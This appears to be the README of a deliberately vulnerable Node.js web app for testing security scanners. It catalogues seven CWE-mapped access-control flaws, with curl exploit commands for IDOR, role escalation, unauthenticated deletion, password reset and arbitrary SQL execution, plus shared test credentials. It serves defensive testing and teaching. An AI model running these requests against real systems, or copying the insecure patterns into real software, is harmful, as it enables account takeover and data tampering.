# Vulnerable Access Control Web Application

⚠️ **WARNING: This application contains intentional security vulnerabilities. Use ONLY for security testing, research, and educational purposes. DO NOT deploy to production or public environments.**

## Overview

This is a deliberately vulnerable web application designed to test security agents' ability to detect Broken Access Control vulnerabilities. The application includes 7 different types of access control vulnerabilities mapped to specific CWE identifiers.

## Features

- User authentication (login/register)
- Role-based access control (user, manager, admin)
- Profile management
- Ticket/support system
- Admin dashboard

## Tech Stack

- **Backend:** Node.js + Express
- **Database:** SQLite (better-sqlite3)
- **Authentication:** Express sessions + bcrypt
- **Frontend:** Vanilla HTML/CSS/JavaScript

## Installation & Setup

### Prerequisites

- Node.js (v14 or higher)
- npm

### Steps

1. **Navigate to the application directory:**
   ```bash
   cd /Users/ruchita/Downloads/CT/vulnerable-app
   ```

2. **Install dependencies:**
   ```bash
   npm install
   ```

3. **Initialize the database:**
   ```bash
   npm run init-db
   ```

4. **Start the server:**
   ```bash
   npm start
   ```

5. **Access the application:**
   Open your browser to `http://localhost:3000`

## Test Accounts

All test accounts use the password: `password123`

| Username | Role    | Description |
|----------|---------|-------------|
| alice    | user    | Regular user account |
| bob      | user    | Another regular user |
| carol    | manager | Manager with elevated privileges |
| dave     | admin   | System administrator |

## Vulnerabilities Catalog

### 1. CWE-639: IDOR (Insecure Direct Object Reference)

**Location:** `server.js:93-115`, `server.js:117-132`

**Endpoints:**
- `GET /api/profile/:id` - View any profile
- `PUT /api/profile/:id` - Update any profile

**Vulnerability:**
- No ownership verification
- Anyone can view/modify any user's profile by changing the ID parameter

**Example Exploit:**
```bash
# Login as alice (user ID 1)
# Then access bob's profile (user ID 2)
curl http://localhost:3000/api/profile/2

# Update carol's profile without authorization
curl -X PUT http://localhost:3000/api/profile/3 \
  -H "Content-Type: application/json" \
  -d '{"full_name":"Hacked","bio":"Unauthorized change"}'
```

### 2. CWE-269: Privilege Escalation

**Location:** `server.js:140-156`

**Endpoint:**
- `POST /api/user/updateRole`

**Vulnerability:**
- Users can escalate their own privileges by sending a role in the request body
- No validation that only admins should modify roles

**Example Exploit:**
```bash
# Login as alice (regular user)
# Then escalate to admin
curl -X POST http://localhost:3000/api/user/updateRole \
  -H "Content-Type: application/json" \
  -H "Cookie: your-session-cookie" \
  -d '{"role":"admin"}'
```

### 3. CWE-862: Missing Authorization

**Location:** `server.js:164-171`, `server.js:173-183`

**Endpoints:**
- `GET /api/admin/users` - List all users
- `DELETE /api/admin/user/:id` - Delete any user

**Vulnerability:**
- No authentication or authorization checks whatsoever
- Anyone can call these admin endpoints

**Example Exploit:**
```bash
# No authentication needed!
curl http://localhost:3000/api/admin/users

# Delete a user without any authorization
curl -X DELETE http://localhost:3000/api/admin/user/2
```

### 4. CWE-863: Incorrect Authorization

**Location:** `server.js:191-207`, `server.js:209-236`

**Endpoints:**
- `GET /api/tickets/all` - View all tickets
- `PUT /api/tickets/:id/edit` - Edit tickets

**Vulnerability:**
- `/api/tickets/all`: Only checks if user is logged in, not their role
- `/api/tickets/:id/edit`: Trusts client-provided `userId` instead of session

**Example Exploit:**
```bash
# Login as alice (regular user)
# View ALL tickets in the system (should be admin-only)
curl http://localhost:3000/api/tickets/all \
  -H "Cookie: your-session-cookie"

# Edit bob's ticket by providing his userId in the body
curl -X PUT http://localhost:3000/api/tickets/1/edit \
  -H "Content-Type: application/json" \
  -H "Cookie: your-session-cookie" \
  -d '{"userId":2,"title":"Modified","description":"Changed","status":"closed"}'
```

### 5. CWE-284: Improper Access Control

**Location:** `server.js:244-258`, `server.js:260-270`

**Endpoints:**
- `GET /api/admin/stats` - Get system statistics
- `POST /api/admin/reset-password/:id` - Reset any user's password

**Vulnerability:**
- Inconsistent access controls across endpoints
- `/api/admin/stats`: Checks `session.role` which can be manipulated via privilege escalation
- `/api/admin/reset-password/:id`: No access control at all

**Example Exploit:**
```bash
# First escalate to admin (CWE-269)
# Then access stats
curl http://localhost:3000/api/admin/stats \
  -H "Cookie: your-session-cookie"

# Reset any user's password without authorization
curl -X POST http://localhost:3000/api/admin/reset-password/1 \
  -H "Content-Type: application/json" \
  -d '{"newPassword":"hacked123"}'
```

### 6. CWE-285: Improper Authorization

**Location:** `server.js:278-295`, `server.js:297-309`

**Endpoints:**
- `POST /api/tickets/create` - Create ticket
- `GET /api/tickets/user/:userId` - View user's tickets

**Vulnerability:**
- Backend trusts client-submitted `userId` instead of session
- Can create tickets for other users
- Can view any user's tickets

**Example Exploit:**
```bash
# Create a ticket for bob (userId: 2) while logged in as alice
curl -X POST http://localhost:3000/api/tickets/create \
  -H "Content-Type: application/json" \
  -H "Cookie: your-session-cookie" \
  -d '{"userId":2,"title":"Fake ticket","description":"Created by attacker"}'

# View any user's tickets
curl http://localhost:3000/api/tickets/user/3
```

### 7. CWE-425: Forced Browsing / Direct Request

**Location:** `server.js:317-335`, `server.js:337-347`, `server.js:349-361`

**Endpoints:**
- `GET /api/internal/backup` - Database backup
- `GET /api/internal/debug` - Debug information
- `POST /api/internal/execute` - Execute SQL queries

**Vulnerability:**
- Hidden endpoints not linked in the UI
- No authorization checks
- Discoverable through directory brute-forcing or code review

**Example Exploit:**
```bash
# Access hidden backup endpoint
curl http://localhost:3000/api/internal/backup

# Access debug information
curl http://localhost:3000/api/internal/debug

# Execute arbitrary SQL queries
curl -X POST http://localhost:3000/api/internal/execute \
  -H "Content-Type: application/json" \
  -d '{"query":"SELECT * FROM users"}'
```

## Testing with the UI

1. **Login** to the application using any test account
2. Navigate to the **Dashboard** (`http://localhost:3000/dashboard`)
3. Each vulnerability is demonstrated in a separate card with:
   - Input fields to test the vulnerability
   - Action buttons to trigger the exploit
   - Hints explaining the vulnerability

## Testing with Security Agents

This application is designed to be scanned by automated security testing tools. Expected detections:

- **SAST Tools:** Should detect missing authorization checks in code
- **DAST Tools:** Should discover hidden endpoints and unauthorized access
- **API Security Scanners:** Should identify IDOR and parameter manipulation
- **Penetration Testing Tools:** Should exploit privilege escalation and improper authorization

## Security Agent Test Checklist

Your security agent should be able to detect:

- [ ] IDOR vulnerabilities in profile endpoints
- [ ] Privilege escalation through role modification
- [ ] Missing authentication/authorization on admin endpoints
- [ ] Incorrect authorization logic (checking wrong attributes)
- [ ] Inconsistent access control rules
- [ ] Trust in client-submitted data for authorization
- [ ] Hidden/undocumented endpoints accessible without authorization

## Files Structure

```
vulnerable-app/
├── server.js           # Main application with all vulnerabilities
├── init-db.js          # Database initialization and seeding
├── package.json        # Dependencies
├── views/
│   ├── index.html      # Home page
│   ├── login.html      # Login page
│   ├── register.html   # Registration page
│   └── dashboard.html  # Main dashboard with vulnerability demos
├── app.db             # SQLite database (created after init-db)
└── README.md          # This file
```

## Database Schema

### users
- `id` (PRIMARY KEY)
- `username` (UNIQUE)
- `password` (hashed)
- `email`
- `role` (user|manager|admin)
- `created_at`

### profiles
- `id` (PRIMARY KEY)
- `user_id` (FOREIGN KEY)
- `full_name`
- `bio`
- `phone`
- `address`

### tickets
- `id` (PRIMARY KEY)
- `user_id` (FOREIGN KEY)
- `title`
- `description`
- `status` (open|closed)
- `priority` (low|medium|high)
- `created_at`

## Stopping the Server

Press `Ctrl+C` in the terminal where the server is running.

## Resetting the Database

To reset the database to its initial state:

```bash
npm run init-db
```

This will delete the existing database and create a fresh one with test data.

## Educational Purpose

This application is designed to help:
- Security researchers test detection tools
- Students learn about access control vulnerabilities
- Developers understand common security mistakes
- Security agents validate their detection capabilities

## Disclaimer

This application is intentionally insecure. The vulnerabilities are:
- **NOT** production code
- **NOT** to be used as a template for real applications
- **ONLY** for controlled testing environments
- Educational and research purposes only

## License

MIT License - Use at your own risk for educational purposes only.

## Support

For issues or questions about this vulnerable application, please refer to the code comments marked with `// VULNERABILITY:` for detailed explanations of each security flaw.
